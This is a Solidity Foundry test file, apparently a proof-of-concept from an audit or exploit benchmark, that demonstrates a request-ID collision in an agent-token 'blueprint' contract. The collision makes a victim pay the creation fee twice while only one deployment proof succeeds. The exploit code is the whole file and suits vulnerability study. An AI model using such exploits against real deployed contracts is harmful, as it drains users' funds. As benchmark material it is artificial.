// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L09_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);
    address private constant WORKER = address(0x1234);
    uint256 private constant COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setupPayment();

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        vm.startPrank(VICTIM);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));
        bytes32 req2 = blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken));
        vm.stopPrank();

        assertEq(req1, req2, "requestIDs should collide");

        vm.startPrank(WORKER);
        blueprint.submitDeploymentRequest(pid, req1);
        blueprint.submitProofOfDeployment(pid, req1, "proof1");
        vm.stopPrank();

        vm.startPrank(WORKER);
        vm.expectRevert(bytes("Already submitted proof"));
        blueprint.submitProofOfDeployment(pid, req2, "proof2");
        vm.stopPrank();

        assertEq(mockToken.balanceOf(VICTIM), 1000e18 - 2 * COST, "victim paid twice");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 2 * COST, "fees collected twice");
    }
}
